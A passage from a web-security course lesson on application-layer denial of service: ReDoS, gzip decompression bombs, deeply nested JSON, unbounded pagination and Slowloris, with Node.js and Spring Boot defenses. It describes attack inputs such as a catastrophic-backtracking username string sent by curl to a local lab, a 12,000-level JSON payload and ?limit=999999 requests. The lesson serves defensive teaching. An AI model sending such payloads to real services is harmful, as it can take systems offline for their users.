      <td>Two greedy <code>.*</code> compete over the same prefix in <code>O(n^2)</code></td>
      <td><code>^[^=]*=$</code> (no earlier <code>=</code>) or <code>^.*=$</code> (single wildcard)</td>
    </tr>
  </tbody>
</table>
<p><strong>JavaScript note &amp; RE2 in Node.js:</strong> Unlike Java or PCRE, JavaScript's built-in <code>RegExp</code> does <strong>not</strong> support possessive quantifiers (<code>++</code>) or atomic groups (<code>(?&gt;...)</code>) — only an advanced emulation trick using a positive lookahead + backreference <code>(?=(...))&#92;1</code> (hard to read, so prefer a clean linear rewrite). When you need guaranteed <code>O(n)</code> linear execution in Node.js, install the npm package <strong><code>re2</code></strong> (a native C++ V8 binding to Google's RE2: <code>new RE2('^[a-zA-Z0-9]{3,64}$').test(input)</code>) — keeping in mind that RE2 intentionally <strong>does not support backreferences (<code>&#92;1</code>) or lookarounds (<code>(?=...)</code>, <code>(?&lt;!...)</code>)</strong> to preserve its linear-time guarantee. If you must run arbitrary user-supplied regexes with full JS syntax, execute them inside a <code>node:worker_threads</code> Worker with a timeout that calls <code>worker.terminate()</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I will wrap my regex in <code>Promise.race</code> with a <code>setTimeout</code> of 100 ms so a slow regex automatically cancels!"</strong> This is one of the most dangerous misconceptions in Node.js! Because <code>RegExp.prototype.test()</code> executes <strong>synchronously</strong> on the single Event Loop thread, JavaScript <strong>cannot run your <code>setTimeout</code> callback while the regex is stuck backtracking</strong>. Your timeout will sit waiting in the timer queue for 60 seconds and only fire <em>after</em> the server has already been frozen for 60 seconds! To truly prevent ReDoS: (1) cap input length first, (2) rewrite the regex to be linear-time (zero nested or overlapping quantifiers) or use a linear-time engine such as <strong>RE2</strong> (<code>re2</code> npm binding for Node.js, <code>com.google.re2j</code> for Java), and (3) if you ever must execute untrusted user-supplied regexes (e.g. a search tool), run them inside a separate <code>worker_threads</code> Worker that the main thread can kill with <code>worker.terminate()</code>.</p></div>

<h3>3. Giant payloads, deeply nested JSON, and Decompression Bombs</h3>
<p>CPU is only half the story. The other half of self-inflicted DoS is <strong>memory (RAM) and call-stack exhaustion</strong> — picking up directly from the file-size caps in <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a> and the XML Bomb (Billion Laughs) we saw in <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Lesson 6.3</a>.</p>

<p>Here are the three payload attacks that repeatedly knock out real Node.js and Java APIs:</p>
<ol>
  <li><strong>Oversized raw HTTP bodies (CWE-400 / CWE-770):</strong> Express's built-in <code>express.json()</code> defaults to a safe <code>100kb</code> limit — yet developers routinely raise it globally to <code>50mb</code> so one endpoint can accept Base64 images. Remember: a 50 MB JSON string does <em>not</em> use 50 MB of RAM! Node holds the raw Buffers, converts them to a UTF-16 JavaScript string (doubling memory for ASCII text), and then <code>JSON.parse()</code> allocates V8 heap objects that consume several times the input byte size. Just <strong>a handful of concurrent 50 MB requests</strong> push a default Node.js container past its heap limit and crash it with <code>FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory</code>!</li>
  <li><strong>Gzip Decompression Bombs (CWE-409):</strong> HTTP allows clients to compress request bodies using <code>Content-Encoding: gzip</code> (and middleware like Express's <code>body-parser</code> automatically inflates gzip bodies unless configured carefully!). Because 5 MB of repeated letter <code>'A'</code> compresses down to roughly <strong>5 KB</strong> (over <strong>1,000x compression</strong>), an attacker can send a tiny 5 KB request that sails right past a 100 KB proxy body check — and then explodes to 5 MB (or 500 MB from a 500 KB gzip!) inside your server's RAM the instant you decompress it! (In file uploads, the exact same trick is a <strong>Zip Bomb</strong> — classically demonstrated by <code>42.zip</code> and David Fifield's 2019 non-recursive <code>zbsm.zip</code>, where ~42 KB expands to ~5.5 GB.)</li>
  <li><strong>Deeply Nested JSON (CWE-400):</strong> A JSON document like <code>{"a":{"a":{"a":...}}}</code> nested 12,000 levels deep is only <strong>~72 KB</strong> — small enough to slip right past a <code>100kb</code> body limit! Yet if any middleware, DTO mapper, sanitizer, or validation helper traverses that object using naive recursion, JavaScript immediately blows its Call Stack with <code>RangeError: Maximum call stack size exceeded</code>.</li>
</ol>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-4-redos-a2.webp" alt="Decompression bomb and oversized payload exhaustion versus layered size enforcement: on the left, a tiny compressed request expands unchecked inside RAM and crashes the server; on the right, layered checkpoints (proxy limit, streaming byte counter, decompression cap, and JSON depth guard) abort expansion early and keep server memory stable."></p>
<p><em>Above:</em> why you must cap bytes at <strong>every</strong> transformation step. A tiny 5 KB capsule looks harmless at the front door until you let it decompress unchecked in memory.</p>

<p><strong>See all three payload attacks — and how streaming early-abort defenses stop them cold — in Demo 2</strong> (using Node.js built-in <code>node:zlib</code> and <code>node:stream</code>, zero packages installed):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-6-4-redos/02-payload-va-bom-giai-nen.mjs</span>
<span class="tok-comment">// Safely gunzips a stream while capping BOTH compressed and decompressed bytes</span>
export function gunzipBounded(
  compressedStream,
  {
    maxCompressedBytes = MAX_RAW_BYTES,
    maxDecompressedBytes = MAX_DECOMPRESSED_BYTES,
    destroyInputOnError = true,
  } = {},
) {
  return new Promise((resolve, reject) =&gt; {
    const gunzip = zlib.createGunzip();
    const outChunks = [];
    let compressedBytes = 0;
    let decompressedBytes = 0;
    let settled = false;

    const fail = (code, statusCode, message) =&gt; {
      if (settled) return;
      settled = true;
      compressedStream.unpipe(gunzip);
      gunzip.destroy();
      if (destroyInputOnError) compressedStream.destroy(); else compressedStream.pause();
      const err = new Error(message);
      err.code = code;
      err.statusCode = statusCode;
      reject(err);
    };

    compressedStream.on('data', (chunk) =&gt; {
      compressedBytes += chunk.length;
      if (compressedBytes &gt; maxCompressedBytes) {
        fail('ERR_COMPRESSED_TOO_LARGE', 413, &#96;ERR_COMPRESSED_TOO_LARGE: compressed body exceeded &#36;{maxCompressedBytes} bytes&#96;);
      }
    });

    gunzip.on('data', (chunk) =&gt; {
      decompressedBytes += chunk.length;
      if (decompressedBytes &gt; maxDecompressedBytes) {
        fail('ERR_DECOMPRESSED_TOO_LARGE', 413, &#96;ERR_DECOMPRESSED_TOO_LARGE: decompressed output exceeded &#36;{maxDecompressedBytes} bytes (stopped at &#36;{decompressedBytes} bytes)&#96;);
        return;
      }
      outChunks.push(chunk);
    });

    gunzip.on('end', () =&gt; {
      if (!settled) { settled = true; resolve(Buffer.concat(outChunks, decompressedBytes)); }
    });
    compressedStream.on('error', (e) =&gt; fail('ERR_STREAM', 400, e.message));
    gunzip.on('error', (e) =&gt; fail('ERR_INVALID_GZIP', 400, &#96;ERR_INVALID_GZIP: &#36;{e.message}&#96;));
    compressedStream.pipe(gunzip);
  });
}</code></pre>

<div class="out">=== PART 1: GZIP DECOMPRESSION BOMB (CWE-409) ===
  Original: 5242880 bytes (5 MB) -&gt; Gzipped: 5129 bytes (~1022x expansion!)
  [UNSAFE] gunzipSync accepted 5129 B and allocated 5242880 bytes in RAM!
  [SAFE]   BLOCKED (HTTP 413) -&gt; ERR_DECOMPRESSED_TOO_LARGE: decompressed output exceeded 262144 bytes (stopped at 278528 bytes)
  [SAFE]   Normal gzip (45 B -&gt; 25 B) PASS -&gt; {"room":"B301","seats":4}

=== PART 2: CHUNKED STREAM WITHOUT Content-Length (EARLY 413 ABORT) ===
  [SAFE]   200 KB chunked body -&gt; BLOCKED (HTTP 413) -&gt; ERR_PAYLOAD_TOO_LARGE: stream exceeded 65536 bytes (stopped at 81920 bytes)

=== PART 3: DEEPLY NESTED JSON (12,000 LEVELS, ONLY ~72 KB) ===
  Payload size: 72001 bytes (fits inside a 100 KB body limit!)
  [UNSAFE] Recursive walker crashed -&gt; RangeError: Maximum call stack size exceeded
  [SAFE]   Iterative depth guard -&gt; BLOCKED (HTTP 400) -&gt; ERR_JSON_TOO_DEEP: nesting depth exceeded max 20</div>

<p>Look at the exact mechanics proven by that output:</p>
<ul>
  <li><strong>Part 1 (1,022x amplification):</strong> a <code>5,129</code>-byte gzip input expanded to <code>5,242,880</code> bytes (5 MB) under <code>gunzipSync</code>. Under <code>gunzipBounded</code>, the stream aborted right at <code>278,528</code> bytes (the very first chunk crossing our 256 KB ceiling), returning HTTP <code>413</code> and saving over 94% of the wasted RAM — while still accepting normal gzipped JSON cleanly!</li>
  <li><strong>Part 2 (Early abort without <code>Content-Length</code>):</strong> even when the client sends <code>Transfer-Encoding: chunked</code> with no size header at all, <code>readStreamBounded</code> destroyed the stream right at <code>81,920</code> bytes (5 chunks × 16 KB) instead of reading all 200 KB.</li>
  <li><strong>Part 3 (Iterative depth guard):</strong> notice that <code>assertMaxJsonDepth</code> uses an explicit <code>const stack = [{ node: root, depth: 0 }]</code> array loop instead of calling itself recursively — so it can inspect a 12,000-level JSON tree and throw <code>400 ERR_JSON_TOO_DEEP</code> without ever overflowing JavaScript's Call Stack!</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I checked <code>Number(req.headers['content-length']) &gt; 65536</code> in middleware, so oversized payloads are blocked."</strong> Never rely on <code>Content-Length</code> alone! First, an attacker can omit <code>Content-Length</code> completely by sending <code>Transfer-Encoding: chunked</code> — now <code>req.headers['content-length']</code> is <code>undefined</code> and your <code>&gt; 65536</code> check evaluates to <code>false</code>! Second, a malicious client can lie or send a <code>5,129</code>-byte <code>Content-Encoding: gzip</code> body whose <code>Content-Length</code> looks tiny while its decompressed size explodes to 5 MB+. Always treat <code>Content-Length</code> only as an <em>early fast-fail hint</em>, and enforce the real hard cap by <strong>counting actual bytes on the incoming stream AND after decompression</strong> (or disable compressed request bodies completely with <code>express.json({ inflate: false, limit: '64kb' })</code> if your clients do not need gzip uploads).</p></div>

<h3>4. Other "invisible" DoS traps in your code: unbounded pagination, O(n^2) loops, and Slowloris</h3>
<p>Even if your regexes are linear and your body size is capped at 64 KB, three more everyday bugs inside backend code can still bring your service to its knees:</p>
<ol>
  <li><strong>Unbounded pagination and batch endpoints (OWASP <code>API4:2023 Unrestricted Resource Consumption</code>):</strong> imagine an endpoint <code>GET /api/bookings?page=1&amp;limit=20</code> where the developer writes <code>take: Number(req.query.limit) || 20</code>. An attacker changes the URL to <code>?limit=999999</code>. PostgreSQL scans hundreds of thousands of rows, ships them over the wire to Node.js, Prisma allocates hundreds of thousands of JS objects, and <code>JSON.stringify()</code> freezes the Event Loop while generating a 100 MB response! The exact same bug appears in bulk endpoints like <code>POST /api/bookings/bulk-delete</code> accepting an unbounded array <code>{ "ids": [ ... 50,000 items ... ] }</code>. Fix: <strong>always clamp <code>limit</code> on the server</strong> (e.g., <code>1..100</code>, default <code>20</code>) and cap every input array length (e.g., max <code>50</code> items).</li>
  <li><strong>Algorithmic complexity DoS (<code>O(n^2)</code> in business logic):</strong> checking whether each ID in a user-supplied list exists in a blocklist using <code>blockedIds.includes(id)</code> inside a loop takes <code>O(n * m)</code> comparisons. Replace the array lookup with a <code>Set</code> (<code>O(1)</code> average lookup) and the whole operation drops to <code>O(n + m)</code>!</li>
  <li><strong>Missing HTTP timeouts &amp; Slowloris (trickle attacks):</strong> what if an attacker opens 500 TCP sockets to your server and drips <strong>1 header byte every 10 seconds</strong> without ever finishing the HTTP request? Without strict timeouts, every socket stays open indefinitely until the server hits its file-descriptor or connection limit and rejects legitimate users. Always configure timeouts at <strong>both</strong> Nginx (<code>client_header_timeout</code>, <code>client_body_timeout</code>) and Node.js <code>http.Server</code> (<code>headersTimeout</code>, <code>requestTimeout</code>, <code>keepAliveTimeout</code>, <code>maxHeadersCount</code> — note that modern Node.js sets safer defaults such as <code>headersTimeout = 60s</code> and <code>requestTimeout = 300s</code>, which are still far too generous for a public REST API and should be tightened to 10–30 seconds!).</li>
</ol>

<p><strong>Run Demo 3</strong> to see the real byte &amp; millisecond difference between unbounded vs. clamped pagination and <code>Array.includes</code> (<code>O(n*m)</code>) vs. <code>Set.has</code> (<code>O(n+m)</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-6-4-redos/03-gioi-han-phan-trang-va-o-n2.mjs</span>
export const DEFAULT_PAGE_LIMIT = 20;
export const MAX_PAGE_LIMIT = 100;

export function normalizePagination(query = {}) {
  const rawPage = Number.parseInt(String(query.page ?? '1'), 10);
  const rawLimit = Number.parseInt(String(query.limit ?? DEFAULT_PAGE_LIMIT), 10);

  const page = Number.isFinite(rawPage) &amp;&amp; rawPage &gt;= 1 ? Math.min(rawPage, 1000) : 1;
  const limit = Number.isFinite(rawLimit) &amp;&amp; rawLimit &gt;= 1
    ? Math.min(rawLimit, MAX_PAGE_LIMIT)
    : DEFAULT_PAGE_LIMIT;

  return { page, limit, offset: (page - 1) * limit };
}

<span class="tok-comment">// [UNSAFE] O(n * m) vs [SAFE] O(n + m)</span>
export function findBlockedNaive(submittedIds, blockedIds) {
  return submittedIds.filter((id) =&gt; blockedIds.includes(id));
}
export function findBlockedFast(submittedIds, blockedIds) {
  const blockedSet = new Set(blockedIds);
  return submittedIds.filter((id) =&gt; blockedSet.has(id));
}</code></pre>

<div class="out">=== PART 1: UNBOUNDED PAGINATION (?limit=999999) ===
  [UNSAFE] ?limit=999999 -&gt; returned 5000 rows (572787 bytes JSON)
  [SAFE]   ?limit=999999 -&gt; clamped to limit=100, returned 100 rows (11129 bytes JSON)
  [SAFE]   500 batch ids -&gt; BLOCKED (HTTP 400) -&gt; ERR_BATCH_TOO_LARGE: received 500 ids, max allowed is 50

=== PART 2: ALGORITHMIC COMPLEXITY DoS (O(n*m) vs O(n+m)) ===
  Dataset: 20000 submitted x 20000 blocked (400,000,000 worst-case pairs)
  [UNSAFE] Array.includes O(n*m): hits=1 | time=724.04 ms
  [SAFE]   Set.has        O(n+m): hits=1 | time=5.43 ms</div>

<p>That single swap from <code>blockedIds.includes(id)</code> to <code>blockedSet.has(id)</code> cut CPU time from <strong>724.04 ms down to 5.43 ms</strong> (more than 130x faster!), while clamping <code>limit</code> shrank the response payload from <strong>572 KB down to 11 KB</strong>.</p>

<p>Never rely on a single wall to stop application-layer DoS. Combine all five layers from the outer edge down to the database:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Edge &amp; Nginx</span><span class="lz-v">Drop oversized bodies and slow connections before they ever touch Node.js or Java: <code>client_max_body_size 1m;</code>, <code>client_header_timeout 10s;</code>, <code>client_body_timeout 10s;</code>, plus <code>limit_req</code> rate limiting (see <a href="/courses/nginx">Nginx</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · HTTP Server</span><span class="lz-v">Tighten server socket timeouts and header caps: Node.js <code>headersTimeout</code> (10s), <code>requestTimeout</code> (15–30s), <code>maxHeadersCount</code> (50); Spring Boot / Tomcat <code>connection-timeout</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Body &amp; Stream</span><span class="lz-v">Set tight <strong>default</strong> body limits (<code>64kb</code>–<code>100kb</code> in Express; Nginx <code>client_max_body_size</code> + a byte-counting <code>OncePerRequestFilter</code> in Spring Boot), disable unnecessary <code>inflate</code> (gzip request bodies) or cap decompressed bytes on the stream, and route large file uploads directly to presigned R2/S3 URLs (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Validation &amp; Regex</span><span class="lz-v">Check string length, array length, and JSON depth <strong>before</strong> running regex or business logic. Use linear-time regexes (or RE2), never nested quantifiers.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 5 · Logic, Queue &amp; DB</span><span class="lz-v">Clamp pagination <code>limit</code> (e.g. <code>&lt;= 100</code>), use <code>Set</code>/<code>Map</code> for lookups, set PostgreSQL <code>statement_timeout</code>, and push heavy CPU jobs (password hashing, image/video resize, PDF export) behind rate limits (<a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Lesson 4.4</a>) and background queues (<a href="/courses/background-jobs">Queues &amp; Background Jobs</a>).</span></div>
</div>

<h3>5. In production: Node.js (Express, Nginx &amp; local curl lab) — and Over in Spring Boot (Java)</h3>

<h4>5A. Hands-on local HTTP lab on <code>127.0.0.1:18564</code></h4>
<p>We included a ready-to-run zero-dependency HTTP server in <code>chay/sec-6-4-redos/05-lab-http-cuc-bo.mjs</code> (listening strictly on <code>127.0.0.1:18564</code>) that wires together <code>headersTimeout</code>, <code>requestTimeout</code>, <code>gunzipBounded</code>, <code>readStreamBounded</code>, <code>assertMaxJsonDepth</code>, <code>validateUsernameSafe</code>, and <code>listBookingsSafe</code>. Notice one subtle HTTP socket detail in the lab: on an oversized HTTP request, calling <code>req.destroy()</code> <em>before</em> writing the response tears down the underlying TCP socket immediately (leaving <code>curl</code> with <code>Empty reply from server</code>). Instead, the lab passes <code>{ destroyOnOverflow: false }</code> so the stream pauses, flushes HTTP <code>413</code> with <code>Connection: close</code> first, and closes the socket inside <code>res.once('finish', ...)</code>. Start it on your laptop and send the three <code>curl</code> probes:</p>

<pre><code class="language-bash"><span class="tok-comment"># Terminal 1 — start the local lab (127.0.0.1 only)</span>
node chay/sec-6-4-redos/05-lab-http-cuc-bo.mjs

<span class="tok-comment"># Terminal 2 — 1) Test ReDoS protection on /safe/check-username (returns 400 in &lt;1 ms)</span>
curl -i -X POST http://127.0.0.1:18564/safe/check-username &#92;
  -H 'Content-Type: application/json' &#92;
  -d '{"username":"aaaaaaaaaaaaaaaaaaaaaaaaaa!"}'

<span class="tok-comment"># 2) Test pagination clamping (returns limit=100, NOT 999999)</span>
curl -s 'http://127.0.0.1:18564/safe/bookings?limit=999999' | head -c 200

<span class="tok-comment"># 3) Test 413 Payload Too Large with a 100 KB body against the 64 KB cap</span>
node -e 'process.stdout.write(JSON.stringify({username:"a".repeat(100000)}))' | &#92;
  curl -i -X POST http://127.0.0.1:18564/safe/check-username &#92;
    -H 'Content-Type: application/json' --data-binary @-</code></pre>

<div class="out">=== 1) ReDoS protection on /safe/check-username ===
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8
Content-Length: 62
Date: Sun, 29 Nov 2026 16:43:05 GMT
Connection: keep-alive
Keep-Alive: timeout=65

{"error":"ERR_FORMAT: only 3-64 ASCII letters/digits allowed"}

=== 2) Pagination clamping (?limit=999999) ===
{"page":1,"limit":100,"total":500,"items":[{"id":1,"room":"B300"},{"id":2,"room":"B301"},{"id":3,"room":"B302"},{"id":4,"room":"B303"},{"id":5,"room":"B304"},{"id":6,"room":"B305"},{"id":7,"room":"B30

=== 3) Oversized 100 KB body against 64 KB cap (HTTP 413) ===
HTTP/1.1 413 Payload Too Large
Content-Type: application/json; charset=utf-8
Content-Length: 33
Connection: close
Date: Sun, 29 Nov 2026 16:43:05 GMT

{"error":"ERR_PAYLOAD_TOO_LARGE"}</div>

<h4>5B. Production Express + Nginx configuration</h4>
<p>Notice the golden rule in Express: keep the <strong>global</strong> body limit small and disable gzip request-body inflation unless your clients explicitly send compressed requests; if one specific route genuinely needs a larger JSON body (say, importing a rich document), mount a separate parser <em>only on that route</em> (illustrative snippet — not executed in this lesson; same principles as Demos 2–3 above):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Express: tight global defaults + route-specific limit + server timeouts</span>
import express from 'express';

const app = express();

<span class="tok-comment">// 1. Tight global defaults: 64 KB max, disable gzip request inflation if unused, cap URL params</span>
app.use(express.json({ limit: '64kb', inflate: false }));
app.use(express.urlencoded({ limit: '64kb', extended: false, parameterLimit: 100 }));

<span class="tok-comment">// 2. Only ONE authenticated route that truly needs a larger body gets its own parser</span>
app.post('/api/admin/import-report',
  requireAdmin,
  express.json({ limit: '512kb', inflate: false }),
  handleImportReport,
);

<span class="tok-comment">// 3. Configure HTTP server timeouts against Slowloris</span>
const server = app.listen(3000);
server.headersTimeout = 10_000;   <span class="tok-comment">// 10s to finish headers</span>
server.requestTimeout = 20_000;   <span class="tok-comment">// 20s total request duration</span>
server.keepAliveTimeout = 65_000; <span class="tok-comment">// If upstream keepalive is enabled, MUST exceed Nginx's upstream keepalive_timeout (default 60s) to avoid intermittent 502s</span>
server.maxHeadersCount = 50;</code></pre>

<p>In front of Express on your VPS, <strong>Nginx</strong> acts as the outer steel door (see <a href="/courses/nginx">Nginx</a>; illustrative config — not executed in this lesson):</p>

<pre><code class="language-text"># /etc/nginx/sites-available/api.conf
server {
    # Hard global ceiling for regular API traffic (stops giant bodies before Node.js wakes up)
    client_max_body_size 1m;

    # Cut Slowloris trickle attacks early
    client_header_timeout 10s;
    client_body_timeout   10s;
    send_timeout          15s;
    keepalive_timeout     15s;   # Client-facing idle timeout (NOT the upstream keepalive timeout to Node.js)

    location /api/ {
        proxy_pass http://127.0.0.1:3000;
        proxy_read_timeout 20s;
    }
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I put <code>express.json({ limit: '50mb' })</code> globally because one endpoint accepts Base64 images, and added IP rate limiting so we are safe."</strong> Two fatal flaws! First, opening a 50 MB body parser globally means <em>every</em> public endpoint (<code>/login</code>, <code>/health</code>, <code>/search</code>) will happily buffer 50 MB of JSON into V8 RAM before your route handler even rejects the fields. Second, even a strict rate limit of 30 requests/minute still lets an attacker fire 30 concurrent 50 MB bodies (1.5 GB of raw JSON + several GB of parsed objects!) or 30 ReDoS strings in the very first second — enough to crash the server before the rate limiter even kicks in. Keep global JSON tiny (<code>64kb</code>–<code>100kb</code>), move file uploads to multipart or presigned R2/S3 URLs (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>), and remember rate limiting is a <em>complement</em> to, never a replacement for, safe code and size caps.</p></div>

<h4>5C. Over in Spring Boot (Java)</h4>
<p>If you also build backends with <strong>Spring Boot</strong> (see <a href="/courses/spring-boot">Spring Boot</a>), map each Node.js defense directly to its Spring Boot equivalent using this 4-row cheatsheet — paying special attention to the JSON body-limit gotcha:</p>
<table>
  <thead>
    <tr>
      <th>Protection area</th>
      <th>Node.js (Express)</th>
      <th>Spring Boot (Java / Tomcat)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Regex / ReDoS</strong></td>
      <td>V8 <code>RegExp</code> is backtracking NFA → check length first + linear regex, or use npm <code>re2</code></td>
      <td><code>java.util.regex.Pattern</code> is ALSO backtracking NFA! Use <code>@Size</code> + linear regex, or Java's <strong>possessive quantifier</strong> (e.g. <code>^([a-zA-Z0-9]++)+$</code>, where <code>++</code> refuses to give back matched chars), or Google's linear <code>com.google.re2j.Pattern</code>. (Bean Validation does not guarantee <code>@Size</code> runs before <code>@Pattern</code>, so the regex itself must still be safe.)</td>
    </tr>
    <tr>
      <td><strong>Request body &amp; Gzip</strong></td>
      <td><code>express.json({ limit: '64kb', inflate: false })</code> (Express auto-inflates gzip by default unless disabled)</td>
      <td><strong>Spring Boot has NO default JSON <code>@RequestBody</code> size cap!</strong> <code>server.tomcat.max-http-form-post-size</code> ONLY limits <code>application/x-www-form-urlencoded</code> forms, and <code>max-swallow-size</code> does NOT cap JSON either. (On the plus side, Spring does <strong>not</strong> auto-decompress incoming <code>Content-Encoding: gzip</code> requests unless you explicitly register a decompression filter.) Enforce JSON caps via Nginx <code>client_max_body_size</code> AND a custom <code>OncePerRequestFilter</code> that checks <code>Content-Length</code> + counts real streamed bytes.</td>
    </tr>
    <tr>
      <td><strong>JSON depth</strong></td>
      <td><code>JSON.parse()</code> has no built-in depth limit → use iterative <code>assertMaxJsonDepth</code></td>
      <td>Jackson 2.15+ enforces <code>StreamReadConstraints</code> (default max nesting depth <code>1000</code>, max string length <code>20_000_000</code>), which you can tighten (e.g. depth <code>20</code>) on <code>ObjectMapper</code></td>
    </tr>
    <tr>
      <td><strong>Pagination</strong></td>
      <td>Clamp <code>limit</code> manually in helper (<code>Math.min(limit, 100)</code>)</td>
      <td>Set <code>spring.data.web.pageable.max-page-size: 100</code> in <code>application.yml</code> to automatically clamp <code>?size=999999</code></td>
    </tr>
  </tbody>
</table>

<p>Here is the equivalent Spring Boot configuration, byte-counting JSON body filter, and DTO pattern (illustrative Java/YAML — not executed in this lesson; same defenses as Demos 1–3 above):</p>

<pre><code class="language-java"><span class="tok-comment">// 1. application.yml — Tomcat timeouts, form/multipart caps &amp; Pageable cap</span>
<span class="tok-comment">// NOTE: max-http-form-post-size ONLY caps x-www-form-urlencoded forms, NOT @RequestBody JSON!</span>
<span class="tok-comment">// server:</span>
<span class="tok-comment">//   tomcat:</span>
<span class="tok-comment">//     connection-timeout: 10s</span>
<span class="tok-comment">//     max-http-form-post-size: 64KB   # Form posts ONLY (does NOT limit @RequestBody JSON)</span>
<span class="tok-comment">// spring:</span>
<span class="tok-comment">//   servlet:</span>
<span class="tok-comment">//     multipart:</span>
<span class="tok-comment">//       max-file-size: 5MB</span>
<span class="tok-comment">//       max-request-size: 5MB</span>
<span class="tok-comment">//   data:</span>
<span class="tok-comment">//     web:</span>
<span class="tok-comment">//       pageable:</span>
<span class="tok-comment">//         default-page-size: 20</span>
<span class="tok-comment">//         max-page-size: 100   # Automatically clamps ?size=999999 -&gt; 100!</span>

<span class="tok-comment">// 2. Real JSON @RequestBody cap in Spring: check Content-Length AND count streamed bytes</span>
import jakarta.servlet.*;
import jakarta.servlet.http.*;
import org.springframework.stereotype.Component;
import org.springframework.web.filter.OncePerRequestFilter;
import java.io.IOException;

@Component
public class JsonBodyLimitFilter extends OncePerRequestFilter {
    private static final long MAX_BYTES = 64 * 1024;

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {
        if (req.getContentLengthLong() &gt; MAX_BYTES) {
            res.sendError(413, "ERR_PAYLOAD_TOO_LARGE");
            return;
        }
        // Also wrap getInputStream() with a counting ServletInputStream to abort chunked bodies &gt; MAX_BYTES with 413
        chain.doFilter(new BoundedBodyRequestWrapper(req, MAX_BYTES), res);
    }
}

<span class="tok-comment">// 3. Safe DTO: linear regex (or possessive "^([a-zA-Z0-9]++)+$") + @Size cap</span>
import jakarta.validation.constraints.NotBlank;
import jakarta.validation.constraints.Pattern;
import jakarta.validation.constraints.Size;

public record RegisterRequest(
    @NotBlank
    @Size(min = 3, max = 64)
    @Pattern(regexp = "^[a-zA-Z0-9]{3,64}$")
    String username
) {}</code></pre>

<p><em>Quick Java syntax note:</em> <code>public record RegisterRequest(...)</code> (Java 16+) is a concise immutable data class with auto-generated constructor and getters, and <code>@Size</code> / <code>@Pattern</code> are Jakarta Bean Validation annotations checked automatically when your Spring controller parameter is marked <code>@Valid @RequestBody RegisterRequest req</code>. Even if <code>@Pattern</code> runs before <code>@Size</code>, our linear pattern <code>^[a-zA-Z0-9]{3,64}$</code> (or Java's possessive variant <code>^([a-zA-Z0-9]++)+$</code>) finishes in linear time with zero catastrophic backtracking — and pair <code>JsonBodyLimitFilter</code> with Nginx <code>client_max_body_size</code> so giant JSON bodies are stopped at both layers.</p>

<h3>6. Attacker's lens: real-world outages, advanced variants, detection, and Chapter 6 map</h3>
<p>Do not think ReDoS or self-inflicted DoS only happens in student projects. Some of the largest engineering teams on Earth have been knocked offline by a single bad regex:</p>
<ul>
  <li><strong>Cloudflare Global Outage (July 2, 2019 — source: Cloudflare Official Engineering Postmortem):</strong> Cloudflare deployed a single updated WAF managed rule containing a backtracking regex with adjacent wildcards (<code>.*.*=</code> structure). Across Cloudflare's global edge network, WAF CPU spiked straight to 100%, taking sites behind Cloudflare WAF offline with <code>502 Bad Gateway</code> for roughly <strong>27 minutes</strong>. Cloudflare's permanent fix was to stop running backtracking regexes on untrusted HTTP traffic and migrate to linear-time Rust / RE2-style engines.</li>
  <li><strong>Stack Overflow Outage (July 20, 2016 — source: Stack Overflow Engineering Postmortem):</strong> A single malformed post containing roughly <strong>20,000 consecutive spaces</strong> hit a whitespace-trimming regex running on the .NET backtracking engine. Web server CPUs pegged at 100% and knocked Stack Overflow offline for roughly <strong>34 minutes</strong> — triggered by one malformed post, with zero botnet involved!</li>
  <li><strong>npm Ecosystem ReDoS CVEs — <code>CVE-2022-25883</code> (<code>semver</code>, patched 2023) &amp; <code>CVE-2021-3807</code> (<code>ansi-regex</code>, 2021) (source: NVD / GitHub Security Advisories):</strong> Even if <em>your</em> own regexes are spotless, ReDoS regularly hides inside transitive npm dependencies like version parsers or string-stripping helpers — which is why supply-chain auditing (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>) is mandatory.</li>
</ul>

<p><strong>Advanced variants interviewers love to ask about:</strong></p>
<ul>
  <li><strong>Polynomial ReDoS (<code>O(n^2)</code>) on long inputs:</strong> Many developers only hunt for nested quantifiers <code>(a+)+</code> and miss quadratic patterns like <code>^.*.*=$</code> or <code>&#92;s+$</code>-style patterns. Without a strict length limit on every string field, an <code>O(n^2)</code> pattern still freezes your Event Loop for seconds on a 50 KB string!</li>
  <li><strong>Hash Flooding / HashDoS (Further reading):</strong> Imagine a filing cabinet with 100 labelled drawers (called <strong>buckets</strong>) where a hash function sends each incoming key straight to its drawer in <code>O(1)</code>. In a HashDoS attack, an attacker crafts thousands of keys that all hash into the <em>exact same drawer</em>, forcing the server to scan one giant pile linearly (<code>O(n^2)</code>). Modern V8 (randomised hash seeds) and Java 8+ (automatically switching an overloaded drawer to a balanced search tree) already mitigate classic HashDoS — your main job is simply capping key counts (Express <code>parameterLimit</code> and tight JSON body limits).</li>
  <li><strong>GraphQL Deep Nesting &amp; Query Batching DoS:</strong> If your API exposes GraphQL, a tiny 400-byte query like <code>{ user { friends { friends { friends { ... } } } } }</code> nested 15 levels deep can trigger millions of database rows. Always enforce a <strong>maximum query depth</strong> and a <strong>query complexity limit</strong> (assigning each field or list a cost score — e.g. a list costs much more than a single scalar field — and rejecting any query whose total score exceeds your server budget before it runs).</li>
</ul>

